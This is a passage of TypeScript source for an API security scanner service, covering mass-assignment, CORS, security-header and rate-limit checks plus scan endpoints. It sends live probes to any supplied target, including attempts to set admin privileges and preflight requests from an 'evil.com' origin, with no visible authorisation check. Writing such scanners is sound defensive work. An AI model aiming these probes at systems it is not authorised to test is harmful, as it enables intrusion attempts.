        const { response, body, responseTimeMs } = await makeHttpRequest(postUrl, {
          method: 'POST',
          headers: {
            'User-Agent': 'APISecurityScanner/2.0',
            'Accept': 'application/json',
            'Content-Type': 'application/json',
            ...authHeaders
          },
          body: JSON.stringify({
            ...payload,
            email: `test_${Date.now()}@test.com`, // Unique email to avoid conflicts
            username: `testuser_${Date.now()}`
          }),
          timeout: 5000
        });
        requestsMade++;
        const responseTime = Date.now() - start;

        if ([200, 201].includes(response.status)) {
          const responseBody = body.toLowerCase();
          
          if ((responseBody.includes('admin') || responseBody.includes('isadmin')) && 
              !results.find(r => r.endpoint === endpoint && r.evidence.requestBody?.includes('isAdmin'))) {
            results.push({
              vulnerabilityType: 'mass-assignment-create',
              endpoint,
              method: 'POST',
              severity: 'critical',
              evidence: {
                requestUrl: postUrl,
                requestHeaders: { ...authHeaders, 'Content-Type': 'application/json' },
                requestBody: JSON.stringify({ ...payload, email: '[REDACTED]', username: '[REDACTED]' }),
                responseStatus: response.status,
                responseBody: body.substring(0, 500),
                responseTime
              },
              description: 'Critical mass assignment during resource creation! Admin privileges can be set when creating new resources.',
              remediation: 'NEVER accept isAdmin, role, or privilege fields from user input during creation. Set these values server-side only based on business rules.',
              owaspCategory: 'API03:2023 - Excessive Data Exposure',
              cvssScore: 9.5
            });
          }
        }

        await delay(50);
      } catch (error) {
        // POST failed
      }
    }
  }

  console.log(`[Mass Assignment Test] Found ${results.length} mass assignment vulnerabilities`);
  return results;
}

// ============================================================================
// CORS Misconfiguration Testing Implementation
// ============================================================================

async function testCORS(targetUrl: string, maxRequests: number = 15): Promise<APIScanResult[]> {
  const results: APIScanResult[] = [];
  let requestsMade = 0;

  console.log(`[CORS Test] Testing CORS configuration for: ${targetUrl}`);

  const cleanUrl = targetUrl.replace(/\/$/, '');

  for (const origin of CORS_TEST_ORIGINS) {
    if (requestsMade >= maxRequests) break;

    try {
      const start = Date.now();
      const controller = new AbortController();
      const timeoutId = setTimeout(() => controller.abort(), 5000);
      
      const response = await fetch(cleanUrl, {
        method: 'GET',
        headers: {
          'Origin': origin,
          'Access-Control-Request-Method': 'GET',
          'Access-Control-Request-Headers': 'authorization,content-type',
          'User-Agent': 'APISecurityScanner/2.0'
        },
        signal: controller.signal
      });
      clearTimeout(timeoutId);
      requestsMade++;
      const responseTime = Date.now() - start;

      const acao = response.headers.get('Access-Control-Allow-Origin');
      const acac = response.headers.get('Access-Control-Allow-Credentials');
      const acam = response.headers.get('Access-Control-Allow-Methods');
      const acah = response.headers.get('Access-Control-Allow-Headers');

      // VULNERABILITY: Reflects arbitrary origin
      if (acao === origin) {
        const severity = acac === 'true' ? 'medium' : 'low';
        
        results.push({
          vulnerabilityType: 'cors-arbitrary-origin',
          endpoint: cleanUrl,
          method: 'GET',
          severity,
          evidence: {
            requestUrl: cleanUrl,
            requestHeaders: { Origin: origin },
            responseStatus: response.status,
            responseBody: '',
            responseTime,
            allowOrigin: acao,
            allowCredentials: acac || 'not set',
            allowMethods: acam || 'not set',
            testedOrigin: origin
          },
          description: `CORS misconfiguration: Server reflects arbitrary Origin header value "${origin}". This allows any website to make cross-origin requests to this API.`,
          remediation: 'Configure CORS to only allow trusted origins. Use an explicit allowlist instead of reflecting the Origin header.',
          owaspCategory: 'API05:2023 - Broken Function Level Authorization',
          cvssScore: acac === 'true' ? 6.5 : 4.0
        });

        // If credentials are allowed with arbitrary origin, it's more severe
        if (acac === 'true') {
          results.push({
            vulnerabilityType: 'cors-credentials-arbitrary-origin',
            endpoint: cleanUrl,
            method: 'GET',
            severity: 'medium',
            evidence: {
              requestUrl: cleanUrl,
              requestHeaders: { Origin: origin },
              responseStatus: response.status,
              responseBody: '',
              responseTime,
              allowOrigin: acao,
              allowCredentials: acac,
              issue: 'Credentials allowed with arbitrary origin'
            },
            description: 'CRITICAL: CORS allows credentials (cookies, authorization headers) with arbitrary origins. This enables credential theft via cross-origin attacks.',
            remediation: 'NEVER combine Access-Control-Allow-Credentials: true with wildcard or reflected origins. Use specific trusted origins only.',
            owaspCategory: 'API05:2023 - Broken Function Level Authorization',
            cvssScore: 7.5
          });
        }
      }

      // VULNERABILITY: Wildcard origin with credentials
      if (acao === '*' && acac === 'true') {
        results.push({
          vulnerabilityType: 'cors-wildcard-with-credentials',
          endpoint: cleanUrl,
          method: 'GET',
          severity: 'medium',
          evidence: {
            requestUrl: cleanUrl,
            requestHeaders: { Origin: origin },
            responseStatus: response.status,
            responseBody: '',
            responseTime,
            allowOrigin: acao,
            allowCredentials: acac
          },
          description: 'CORS configuration allows wildcard origin (*) with credentials. Browsers will block this, but it indicates misconfiguration.',
          remediation: 'Remove Access-Control-Allow-Credentials: true when using wildcard origin, or specify exact allowed origins.',
          owaspCategory: 'API05:2023 - Broken Function Level Authorization',
          cvssScore: 4.0
        });
      }

      // VULNERABILITY: Null origin allowed (useful for sandboxed content attacks)
      if (acao === 'null') {
        results.push({
          vulnerabilityType: 'cors-null-origin',
          endpoint: cleanUrl,
          method: 'GET',
          severity: 'low',
          evidence: {
            requestUrl: cleanUrl,
            requestHeaders: { Origin: 'null' },
            responseStatus: response.status,
            responseBody: '',
            responseTime,
            allowOrigin: acao
          },
          description: 'CORS allows "null" origin. This can be exploited from sandboxed iframes or local files.',
          remediation: 'Do not include "null" in your list of allowed origins unless specifically required.',
          owaspCategory: 'API05:2023 - Broken Function Level Authorization',
          cvssScore: 3.0
        });
      }

      // INFO: Exposes too many methods
      if (acam && ['PUT', 'DELETE', 'PATCH'].some(m => acam.toUpperCase().includes(m))) {
        results.push({
          vulnerabilityType: 'cors-permissive-methods',
          endpoint: cleanUrl,
          method: 'GET',
          severity: 'info' as 'low',
          evidence: {
            requestUrl: cleanUrl,
            requestHeaders: { Origin: origin },
            responseStatus: response.status,
            responseBody: '',
            responseTime,
            allowMethods: acam
          },
          description: `CORS exposes dangerous methods: ${acam}. Consider restricting to only necessary methods.`,
          remediation: 'Limit Access-Control-Allow-Methods to only those actually needed (typically GET, POST, OPTIONS).',
          owaspCategory: 'API05:2023 - Broken Function Level Authorization'
        });
      }

      await delay(50);
    } catch (error) {
      console.log(`[CORS Test] Failed for origin ${origin}: ${error instanceof Error ? error.message : 'Unknown error'}`);
    }
  }

  // Test preflight request handling
  try {
    if (requestsMade < maxRequests) {
      const start = Date.now();
      const controller = new AbortController();
      const timeoutId = setTimeout(() => controller.abort(), 5000);
      
      const preflightResponse = await fetch(cleanUrl, {
        method: 'OPTIONS',
        headers: {
          'Origin': 'https://evil.com',
          'Access-Control-Request-Method': 'DELETE',
          'Access-Control-Request-Headers': 'authorization,x-custom-header',
          'User-Agent': 'APISecurityScanner/2.0'
        },
        signal: controller.signal
      });
      clearTimeout(timeoutId);
      requestsMade++;
      const responseTime = Date.now() - start;

      const acao = preflightResponse.headers.get('Access-Control-Allow-Origin');
      const acam = preflightResponse.headers.get('Access-Control-Allow-Methods');

      if (acao === 'https://evil.com' && acam?.toUpperCase().includes('DELETE')) {
        results.push({
          vulnerabilityType: 'cors-preflight-dangerous-methods',
          endpoint: cleanUrl,
          method: 'OPTIONS',
          severity: 'medium',
          evidence: {
            requestUrl: cleanUrl,
            requestHeaders: { Origin: 'https://evil.com', 'Access-Control-Request-Method': 'DELETE' },
            responseStatus: preflightResponse.status,
            responseBody: '',
            responseTime,
            allowOrigin: acao,
            allowMethods: acam
          },
          description: 'CORS preflight allows DELETE method from untrusted origin. This could allow cross-origin deletion of resources.',
          remediation: 'Restrict which methods are allowed via CORS preflight. Do not allow destructive methods from untrusted origins.',
          owaspCategory: 'API05:2023 - Broken Function Level Authorization',
          cvssScore: 6.0
        });
      }
    }
  } catch (error) {
    console.log('[CORS Test] Preflight test failed');
  }

  console.log(`[CORS Test] Found ${results.length} CORS misconfigurations`);
  return results;
}

// ============================================================================
// Security Headers Analysis
// ============================================================================

async function analyzeSecurityHeaders(baseUrl: string): Promise<{ findings: APIScanResult[]; headers: Record<string, string> }> {
  const findings: APIScanResult[] = [];
  const cleanUrl = baseUrl.replace(/\/$/, '');

  console.log(`[Security Headers] Analyzing headers for: ${baseUrl}`);

  try {
    const { response, body, responseTimeMs } = await makeHttpRequest(cleanUrl, {
      method: 'GET',
      headers: { 'User-Agent': 'APISecurityScanner/2.0' },
      timeout: 10000
    });

    const headers: Record<string, string> = {};
    response.headers.forEach((value, key) => {
      headers[key] = value;
    });

    // Critical security headers to check
    const securityHeaderChecks = [
      { 
        header: 'strict-transport-security', 
        name: 'HSTS', 
        severity: 'high' as const,
        description: 'HTTP Strict Transport Security (HSTS) not enabled. Browser may fall back to insecure HTTP.',
        remediation: 'Add Strict-Transport-Security header with max-age of at least 31536000 seconds (1 year) and includeSubDomains.'
      },
      { 
        header: 'content-security-policy', 
        name: 'CSP', 
        severity: 'high' as const,
        description: 'Content Security Policy (CSP) not configured. This increases risk of XSS attacks.',
        remediation: 'Implement Content-Security-Policy header to restrict sources of executable scripts and other content.'
      },
      { 
        header: 'x-content-type-options', 
        name: 'X-Content-Type-Options', 
        severity: 'medium' as const,
        description: 'X-Content-Type-Options header missing. MIME sniffing may be enabled.',
        remediation: 'Add X-Content-Type-Options: nosniff header to prevent MIME type sniffing.'
      },
      { 
        header: 'x-frame-options', 
        name: 'X-Frame-Options', 
        severity: 'medium' as const,
        description: 'X-Frame-Options header missing. Page may be vulnerable to clickjacking attacks.',
        remediation: 'Add X-Frame-Options: DENY or SAMEORIGIN header to prevent clickjacking.'
      },
      { 
        header: 'x-xss-protection', 
        name: 'X-XSS-Protection', 
        severity: 'low' as const,
        description: 'X-XSS-Protection header not set. Legacy browser XSS filter may not be enabled.',
        remediation: 'Consider adding X-XSS-Protection: 1; mode=block for legacy browser protection (note: modern browsers use CSP instead).'
      },
      { 
        header: 'referrer-policy', 
        name: 'Referrer-Policy', 
        severity: 'low' as const,
        description: 'Referrer-Policy header not set. Full URLs may be leaked in Referer header.',
        remediation: 'Add Referrer-Policy header with appropriate value (strict-origin-when-cross-origin recommended).'
      },
      { 
        header: 'permissions-policy', 
        name: 'Permissions-Policy', 
        severity: 'low' as const,
        description: 'Permissions-Policy (formerly Feature-Policy) not configured. Browser features may be over-permissive.',
        remediation: 'Add Permissions-Policy header to restrict browser features like camera, microphone, geolocation.'
      },
      { 
        header: 'cache-control', 
        name: 'Cache-Control (for sensitive)', 
        severity: 'low' as const,
        description: 'Cache-Control header may not properly restrict caching of sensitive data.',
        remediation: 'Ensure Cache-Control: no-store, no-cache, must-revalidate for sensitive endpoints.',
        conditional: () => {
          const cc = headers['cache-control'] || '';
          return !cc.includes('no-store') && response.status === 200;
        }
      }
    ];

    for (const check of securityHeaderChecks) {
      const headerValue = headers[check.header];
      const shouldReport = check.conditional ? check.conditional() : !headerValue;

      if (shouldReport) {
        findings.push({
          vulnerabilityType: 'missing-security-header',
          endpoint: cleanUrl,
          method: 'GET',
          severity: check.severity,
          evidence: {
            requestUrl: cleanUrl,
            requestHeaders: {},
            responseStatus: response.status,
            responseBody: '',
            responseTime: responseTimeMs,
            missingHeader: check.header,
            currentValue: headerValue || 'NOT SET'
          },
          description: check.description,
          remediation: check.remediation,
          owaspCategory: 'API08:2023 - Security Misconfiguration'
        });
      }
    }

    // Check for information disclosure in headers
    const infoDisclosureHeaders = [
      { header: 'server', pattern: /^$/ },
      { header: 'x-powered-by', pattern: /^$/ },
      { header: 'x-aspnet-version', pattern: /.*/ },
      { header: 'x-runtime', pattern: /.*/ },
      { header: 'x-version', pattern: /.*/ }
    ];

    for (const infoHeader of infoDisclosureHeaders) {
      const value = headers[infoHeader.header];
      if (value && value.trim() !== '') {
        findings.push({
          vulnerabilityType: 'information-disclosure-header',
          endpoint: cleanUrl,
          method: 'GET',
          severity: 'low',
          evidence: {
            requestUrl: cleanUrl,
            requestHeaders: {},
            responseStatus: response.status,
            responseBody: '',
            responseTime: responseTimeMs,
            disclosedHeader: infoHeader.header,
            disclosedValue: value
          },
          description: `Server discloses technology information via ${infoHeader.header} header: ${value}`,
          remediation: `Remove or sanitize the ${infoHeader.header} header to prevent technology fingerprinting.`,
          owaspCategory: 'API07:2023 - Identification and Authentication Failures'
        });
      }
    }

    return { findings, headers };
  } catch (error) {
    console.log(`[Security Headers] Analysis failed: ${error instanceof Error ? error.message : 'Unknown error'}`);
    return { findings, headers: {} };
  }
}

// ============================================================================
// Rate Limiting Detection
// ============================================================================

async function detectRateLimiting(
  baseUrl: string,
  endpoint: string,
  authHeaders: Record<string, string>
): Promise<APIScanResult | null> {
  const cleanUrl = baseUrl.replace(/\/$/, '');
  const testUrl = `${cleanUrl}${endpoint}`;
  
  console.log(`[Rate Limit Test] Testing rate limiting on: ${testUrl}`);

  const rapidRequests = 25;
  const responses: Array<{ status: number; time: number }> = [];

  for (let i = 0; i < rapidRequests; i++) {
    try {
      const start = Date.now();
      const { response } = await makeHttpRequest(testUrl, {
        method: 'GET',
        headers: {
          'User-Agent': 'APISecurityScanner/2.0',
          ...authHeaders
        },
        timeout: 3000
      });
      responses.push({ status: response.status, time: Date.now() - start });
    } catch {
      responses.push({ status: 0, time: 0 });
    }
  }

  const status429 = responses.filter(r => r.status === 429).length;
  const status200 = responses.filter(r => r.status === 200).length;
  const hasRateLimiting = status429 > 0;

  if (!hasRateLimiting && status200 > 20) {
    return {
      vulnerabilityType: 'missing-rate-limiting',
      endpoint,
      method: 'GET',
      severity: 'medium',
      evidence: {
        requestUrl: testUrl,
        requestHeaders: authHeaders,
        responseStatus: 200,
        responseBody: '',
        responseTime: 0,
        totalRequests: rapidRequests,
        successfulRequests: status200,
        rateLimitedRequests: status429
      },
      description: `No rate limiting detected after ${rapidRequests} rapid requests. The API accepted ${status200} successful requests without throttling.`,
      remediation: 'Implement rate limiting to prevent brute force attacks, DoS, and abuse. Consider both IP-based and user-based limits. Use standard rate limit headers (X-RateLimit-*).',
      owaspCategory: 'API04:2023 - Unrestricted Resource Consumption',
      cvssScore: 5.3
    };
  } else if (hasRateLimiting) {
    // Return info about rate limiting being present (positive finding)
    const thresholdIndex = responses.findIndex(r => r.status === 429);
    return {
      vulnerabilityType: 'rate-limiting-detected',
      endpoint,
      method: 'GET',
      severity: 'low',
      evidence: {
        requestUrl: testUrl,
        requestHeaders: authHeaders,
        responseStatus: 429,
        responseBody: '',
        responseTime: 0,
        totalRequests: rapidRequests,
        successfulRequests: status200,
        rateLimitedRequests: status429,
        approximateThreshold: thresholdIndex > 0 ? thresholdIndex : rapidRequests
      },
      description: `Rate limiting is active. Got ${status429} rate limit responses out of ${rapidRequests} requests. Threshold appears to be around ${thresholdIndex || 'unknown'} requests.`,
      remediation: 'Rate limiting is properly configured. Ensure limits are appropriate for your use case.',
      owaspCategory: 'API04:2023 - Unrestricted Resource Consumption'
    };
  }

  return null;
}

// ============================================================================
// Target Information Gathering
// ============================================================================

async function gatherTargetInfo(url: string): Promise<TargetInfo> {
  const cleanUrl = url.replace(/\/$/, '');
  const hasHttps = cleanUrl.startsWith('https://');

  try {
    const { response, body } = await makeHttpRequest(cleanUrl, {
      method: 'GET',
      headers: { 'User-Agent': 'APISecurityScanner/2.0' },
      timeout: 15000,
      redirect: 'follow'
    });

    const headers: Record<string, string> = {};
    response.headers.forEach((value, key) => {
      headers[key] = value;
    });

    const technologies: string[] = [];
    
    // Detect from headers
    if (headers['server']) technologies.push(headers['server']);
    if (headers['x-powered-by']) technologies.push(headers['x-powered-by']);

    // Technology detection from body
    const techPatterns = [
      { pattern: /express/i, tech: 'Express.js' },
      { pattern: /next.js|__next/i, tech: 'Next.js' },
      { pattern: /nginx/i, tech: 'Nginx' },
      { pattern: /apache/i, tech: 'Apache' },
      { pattern: /spring/i, tech: 'Spring Boot' },
      { pattern: /django/i, tech: 'Django' },
      { pattern: /flask/i, tech: 'Flask' },
      { pattern: /rails/i, tech: 'Ruby on Rails' },
      { pattern: /asp\.net/i, tech: 'ASP.NET' },
      { pattern: /php/i, tech: 'PHP' },
      { pattern: /laravel/i, tech: 'Laravel' },
      { pattern: /fastapi/i, tech: 'FastAPI' },
      { pattern: /graphql/i, tech: 'GraphQL' }
    ];

    const allText = `${headers['server'] || ''} ${headers['x-powered-by'] || ''} ${body.substring(0, 3000)}`;
    for (const tp of techPatterns) {
      if (tp.pattern.test(allText) && !technologies.includes(tp.tech)) {
        technologies.push(tp.tech);
      }
    }

    // Security headers analysis
    const securityHeaders = {
      hsts: !!headers['strict-transport-security'],
      csp: !!headers['content-security-policy'],
      xContentTypeOptions: !!headers['x-content-type-options'],
      xFrameOptions: !!headers['x-frame-options'],
      xXssProtection: !!headers['x-xss-protection'],
      referrerPolicy: !!headers['referrer-policy'],
      permissionsPolicy: !!headers['permissions-policy']
    };

    return {
      url: cleanUrl,
      statusCode: response.status,
      server: headers['server'],
      technologies,
      hasHttps,
      corsPolicy: {
        allowOrigin: headers['access-control-allow-origin'] || undefined,
        allowCredentials: headers['access-control-allow-credentials'] || undefined
      },
      securityHeaders
    };
  } catch (error) {
    return {
      url: cleanUrl,
      statusCode: 0,
      technologies: [],
      hasHttps,
      securityHeaders: {}
    };
  }
}

// ============================================================================
// Comprehensive Scan Orchestrator
// ============================================================================

async function runComprehensiveScan(request: ScanRequest): Promise<ScanResponse> {
  const scanId = generateId();
  const startTime = Date.now();

  console.log(`\n${'='.repeat(60)}`);
  console.log(`[Scan ${scanId}] Starting comprehensive API security scan`);
  console.log(`[Scan ${scanId}] Target: ${request.targetUrl}`);
  console.log(`${'='.repeat(60)}\n`);

  const results: APIScanResult[] = [];
  let totalRequests = 0;
  const maxRequests = request.maxRequests || 200;
  const rateLimitDelay = request.rateLimitDelay || 100;

  // Build auth headers
  const authHeaders: Record<string, string> = {
    'User-Agent': 'APISecurityScanner/2.0 (Security Audit Tool)',
    'Accept': 'application/json, text/html, */*',
    ...(request.customHeaders || {})
  };

  if (request.authToken) {
    authHeaders['Authorization'] = `Bearer ${request.authToken}`;
  }

  const endpoints = request.endpoints || [];

  try {
    // Phase 1: Gather target information
    console.log(`[Scan ${scanId}] Phase 1: Gathering target information...`);
    const targetInfo = await gatherTargetInfo(request.targetUrl);
    totalRequests++;

    // Phase 2: Run selected scan types
    const scanTypes = request.scanTypes || ['all'];

    const shouldRunAll = scanTypes.includes('all');
    const shouldRunIDOR = shouldRunAll || scanTypes.includes('idor');
    const shouldRunAuth = shouldRunAll || scanTypes.includes('auth');
    const shouldRunInjection = shouldRunAll || scanTypes.includes('injection');
    const shouldRunMassAssignment = shouldRunAll || scanTypes.includes('mass-assignment');
    const shouldRunCORS = shouldRunAll || scanTypes.includes('cors');
    const shouldRunHeaders = shouldRunAll || scanTypes.includes('headers');
    const shouldRunRateLimit = shouldRunAll || scanTypes.includes('rate-limit');

    // IDOR Testing
    if (shouldRunIDOR && totalRequests < maxRequests) {
      console.log(`[Scan ${scanId}] Phase 2a: Running IDOR/BOLA tests...`);
      const idorResults = await testIDOR(
        request.targetUrl,
        endpoints[0] || '/api/users',
        authHeaders,
        maxRequests - totalRequests
      );
      results.push(...idorResults);
      totalRequests += idorResults.length * 5; // Estimate
      await delay(rateLimitDelay);
    }

    // Authentication Testing
    if (shouldRunAuth && totalRequests < maxRequests) {
      console.log(`[Scan ${scanId}] Phase 2b: Running authentication tests...`);
      const authResults = await testBrokenAuth(
        request.targetUrl,
        endpoints,
        authHeaders,
        maxRequests - totalRequests
      );
      results.push(...authResults);
      totalRequests += authResults.length * 3;
      await delay(rateLimitDelay);
    }

    // Injection Testing
    if (shouldRunInjection && totalRequests < maxRequests) {
      console.log(`[Scan ${scanId}] Phase 2c: Running injection tests...`);
      const injectionResults = await testInjection(
        request.targetUrl,
        endpoints,
        authHeaders,
        maxRequests - totalRequests
      );
      results.push(...injectionResults);
      totalRequests += injectionResults.length * 4;
      await delay(rateLimitDelay);
    }

    // Mass Assignment Testing
    if (shouldRunMassAssignment && totalRequests < maxRequests) {
      console.log(`[Scan ${scanId}] Phase 2d: Running mass assignment tests...`);
      const massAssignResults = await testMassAssignment(
        request.targetUrl,
        endpoints,
        authHeaders,
        maxRequests - totalRequests
      );
      results.push(...massAssignResults);
      totalRequests += massAssignResults.length * 3;
      await delay(rateLimitDelay);
    }

    // CORS Testing
    if (shouldRunCORS && totalRequests < maxRequests) {
      console.log(`[Scan ${scanId}] Phase 2e: Running CORS tests...`);
      const corsResults = await testCORS(request.targetUrl, maxRequests - totalRequests);
      results.push(...corsResults);
      totalRequests += corsResults.length * 2;
      await delay(rateLimitDelay);
    }

    // Security Headers Analysis
    if (shouldRunHeaders) {
      console.log(`[Scan ${scanId}] Phase 2f: Analyzing security headers...`);
      const { findings: headerFindings } = await analyzeSecurityHeaders(request.targetUrl);
      results.push(...headerFindings);
      totalRequests++;
      await delay(rateLimitDelay);
    }

    // Rate Limiting Detection
    if (shouldRunRateLimit && totalRequests < maxRequests) {
      console.log(`[Scan ${scanId}] Phase 2g: Checking rate limiting...`);
      const rateLimitResult = await detectRateLimiting(
        request.targetUrl,
        endpoints[0] || '/api/users',
        authHeaders
      );
      if (rateLimitResult) {
        results.push(rateLimitResult);
      }
      totalRequests += 25; // Rate limit test makes ~25 requests
    }

    // Calculate summary
    const endTime = Date.now();
    const criticalCount = results.filter(r => r.severity === 'critical').length;
    const highCount = results.filter(r => r.severity === 'high').length;
    const mediumCount = results.filter(r => r.severity === 'medium').length;
    const lowCount = results.filter(r => r.severity === 'low').length;

    // Risk score calculation (0-100)
    const riskScore = Math.min(100, (
      criticalCount * 25 +
      highCount * 15 +
      mediumCount * 8 +
      lowCount * 3
    ));

    console.log(`\n${'='.repeat(60)}`);
    console.log(`[Scan ${scanId}] Scan completed`);
    console.log(`[Scan ${scanId}] Total findings: ${results.length}`);
    console.log(`[Scan ${scanId}] Critical: ${criticalCount}, High: ${highCount}, Medium: ${mediumCount}, Low: ${lowCount}`);
    console.log(`[Scan ${scanId}] Risk Score: ${riskScore}/100`);
    console.log(`${'='.repeat(60)}\n`);

    return {
      success: true,
      scanId,
      results,
      summary: {
        totalFindings: results.length,
        critical: criticalCount,
        high: highCount,
        medium: mediumCount,
        low: lowCount,
        riskScore,
        duration: endTime - startTime,
        requestsMade: totalRequests
      },
      targetInfo,
      timestamp: new Date()
    };

  } catch (error) {
    console.error(`[Scan ${scanId}] Scan failed:`, error);
    return {
      success: false,
      error: error instanceof Error ? error.message : 'Scan failed unexpectedly',
      timestamp: new Date()
    };
  }
}

// ============================================================================
// HTTP Server & Route Handlers
// ============================================================================

const PORT = process.env.PORT || 3053;

const server = createServer(async (req: IncomingMessage, res: ServerResponse) => {
  // Enable CORS for all responses
  const setCorsHeaders = () => {
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type, Authorization, X-Requested-With');
    res.setHeader('Content-Type', 'application/json');
  };

  setCorsHeaders();

  // Handle OPTIONS preflight
  if (req.method === 'OPTIONS') {
    res.writeHead(204);
    res.end();
    return;
  }

  // Parse URL path
  const url = req.url || '/';
  const pathname = url.split('?')[0];
  const query = new URLSearchParams(url.split('?')[1] || '');

  try {
    // ============================================================
    // GET /health - Health Check Endpoint
    // ============================================================
    if (pathname === '/health' && req.method === 'GET') {
      res.writeHead(200);
      res.end(JSON.stringify({
        status: 'healthy',
        service: 'API Security Scanner',
        version: '2.0.0',
        uptime: process.uptime(),
        timestamp: new Date().toISOString(),
        capabilities: [
          'IDOR/BOLA Testing',
          'Broken Authentication Testing',
          'JWT Security Analysis',
          'SQL Injection Testing',
          'NoSQL Injection Testing',
          'XSS Testing',
          'Command Injection Testing',
          'Mass Assignment Testing',
          'CORS Misconfiguration Testing',
          'Security Header Analysis',
          'Rate Limiting Detection'
        ]
      }, null, 2));
      return;
    }

    // ============================================================
    // POST /api/scan - Full Comprehensive Security Scan
    // ============================================================
    if (pathname === '/api/scan' && req.method === 'POST') {
      let body = '';
      
      await new Promise<void>((resolve) => {
        req.on('data', chunk => { body += chunk.toString(); });
        req.on('end', resolve);
      });

      let scanRequest: ScanRequest;
      try {
        scanRequest = JSON.parse(body);
      } catch {
        res.writeHead(400);
        res.end(JSON.stringify({
          success: false,
          error: 'Invalid JSON in request body',
          timestamp: new Date()
        }));
        return;
      }

      // Validate required fields
      if (!scanRequest.targetUrl) {
        res.writeHead(400);
        res.end(JSON.stringify({
          success: false,
          error: 'Missing required field: targetUrl',
          timestamp: new Date()
        }));
        return;
      }

      // Run the comprehensive scan
      const result = await runComprehensiveScan(scanRequest);
      const statusCode = result.success ? 200 : 500;
      
      res.writeHead(statusCode);
      res.end(JSON.stringify(result, null, 2));
      return;
    }

    // ============================================================
    // POST /api/test/idor - IDOR Vulnerability Testing Only
    // ============================================================
    if (pathname === '/api/test/idor' && req.method === 'POST') {
      let body = '';
      
      await new Promise<void>((resolve) => {
        req.on('data', chunk => { body += chunk.toString(); });
        req.on('end', resolve);
      });

      let config: { targetUrl: string; endpoint?: string; customHeaders?: Record<string, string>; authToken?: string; maxRequests?: number };
      try {
        config = JSON.parse(body);
      } catch {
        res.writeHead(400);
        res.end(JSON.stringify({ success: false, error: 'Invalid JSON', timestamp: new Date() }));
        return;
      }

      if (!config.targetUrl) {
        res.writeHead(400);
        res.end(JSON.stringify({ success: false, error: 'Missing targetUrl', timestamp: new Date() }));
        return;
      }

      const authHeaders: Record<string, string> = {
        'User-Agent': 'APISecurityScanner/2.0',
        'Accept': 'application/json',
        ...(config.customHeaders || {})
      };

      if (config.authToken) {
        authHeaders['Authorization'] = `Bearer ${config.authToken}`;
      }

      try {
        const results = await testIDOR(
          config.targetUrl,
          config.endpoint || '/api/users',
          authHeaders,
          config.maxRequests || 50
        );

        res.writeHead(200);
        res.end(JSON.stringify({
          success: true,
          testType: 'idor',
          results,
          summary: {
            totalFindings: results.length,
            critical: results.filter(r => r.severity === 'critical').length,
            high: results.filter(r => r.severity === 'high').length,
            medium: results.filter(r => r.severity === 'medium').length,
            low: results.filter(r => r.severity === 'low').length
          },
          timestamp: new Date()
        }, null, 2));
      } catch (error) {
        res.writeHead(500);
        res.end(JSON.stringify({
          success: false,
          error: error instanceof Error ? error.message : 'IDOR test failed',
          timestamp: new Date()
        }));
      }
      return;
    }

    // ============================================================
    // POST /api/test/auth - Authentication Bypass Testing Only
    // ============================================================
    if (pathname === '/api/test/auth' && req.method === 'POST') {
      let body = '';
      
      await new Promise<void>((resolve) => {
        req.on('data', chunk => { body += chunk.toString(); });
        req.on('end', resolve);
      });

      let config: { targetUrl: string; endpoints?: string[]; customHeaders?: Record<string, string>; authToken?: string; maxRequests?: number };
      try {
        config = JSON.parse(body);
      } catch {
        res.writeHead(400);
        res.end(JSON.stringify({ success: false, error: 'Invalid JSON', timestamp: new Date() }));
        return;
      }

      if (!config.targetUrl) {
        res.writeHead(400);
        res.end(JSON.stringify({ success: false, error: 'Missing targetUrl', timestamp: new Date() }));
        return;
      }

      const authHeaders: Record<string, string> = {
        'User-Agent': 'APISecurityScanner/2.0',
        'Accept': 'application/json',
        ...(config.customHeaders || {})
      };

      if (config.authToken) {
        authHeaders['Authorization'] = `Bearer ${config.authToken}`;
      }

      try {
        const results = await testBrokenAuth(
          config.targetUrl,
          config.endpoints || [],
          authHeaders,
          config.maxRequests || 30
        );

        res.writeHead(200);
        res.end(JSON.stringify({
          success: true,
          testType: 'authentication',
          results,
          summary: {
            totalFindings: results.length,
            critical: results.filter(r => r.severity === 'critical').length,
            high: results.filter(r => r.severity === 'high').length,
            medium: results.filter(r => r.severity === 'medium').length,
            low: results.filter(r => r.severity === 'low').length
          },
          timestamp: new Date()
        }, null, 2));
      } catch (error) {
        res.writeHead(500);
        res.end(JSON.stringify({
          success: false,
          error: error instanceof Error ? error.message : 'Authentication test failed',
          timestamp: new Date()
        }));
      }
      return;
    }

    // ============================================================
    // POST /api/test/injection - Injection Vulnerability Testing Only
    // ============================================================
    if (pathname === '/api/test/injection' && req.method === 'POST') {
      let body = '';
      
      await new Promise<void>((resolve) => {
        req.on('data', chunk => { body += chunk.toString(); });
        req.on('end', resolve);
      });

      let config: { targetUrl: string; endpoints?: string[]; customHeaders?: Record<string, string>; authToken?: string; maxRequests?: number };
      try {
        config = JSON.parse(body);
      } catch {
        res.writeHead(400);
        res.end(JSON.stringify({ success: false, error: 'Invalid JSON', timestamp: new Date() }));
        return;
      }

      if (!config.targetUrl) {
        res.writeHead(400);
        res.end(JSON.stringify({ success: false, error: 'Missing targetUrl', timestamp: new Date() }));
        return;
      }

      const authHeaders: Record<string, string> = {
        'User-Agent': 'APISecurityScanner/2.0',
        'Accept': 'application/json',
        ...(config.customHeaders || {})
      };

      if (config.authToken) {
        authHeaders['Authorization'] = `Bearer ${config.authToken}`;
      }

      try {
        const results = await testInjection(
          config.targetUrl,
          config.endpoints || [],
          authHeaders,
          config.maxRequests || 80
        );

        res.writeHead(200);
        res.end(JSON.stringify({
          success: true,
          testType: 'injection',
          results,
          summary: {
            totalFindings: results.length,
            critical: results.filter(r => r.severity === 'critical').length,
            high: results.filter(r => r.severity === 'high').length,
            medium: results.filter(r => r.severity === 'medium').length,
            low: results.filter(r => r.severity === 'low').length,
            breakdown: {
              sqli: results.filter(r => r.vulnerabilityType.includes('sql')).length,
              nosql: results.filter(r => r.vulnerabilityType.includes('nosql')).length,
              xss: results.filter(r => r.vulnerabilityType.includes('xss')).length,
              command: results.filter(r => r.vulnerabilityType.includes('command')).length
            }
          },
          timestamp: new Date()
        }, null, 2));
      } catch (error) {
        res.writeHead(500);
        res.end(JSON.stringify({
          success: false,
          error: error instanceof Error ? error.message : 'Injection test failed',
          timestamp: new Date()
        }));
      }
      return;
    }

    // ============================================================
    // Default: 404 Not Found
    // ============================================================
    res.writeHead(404);
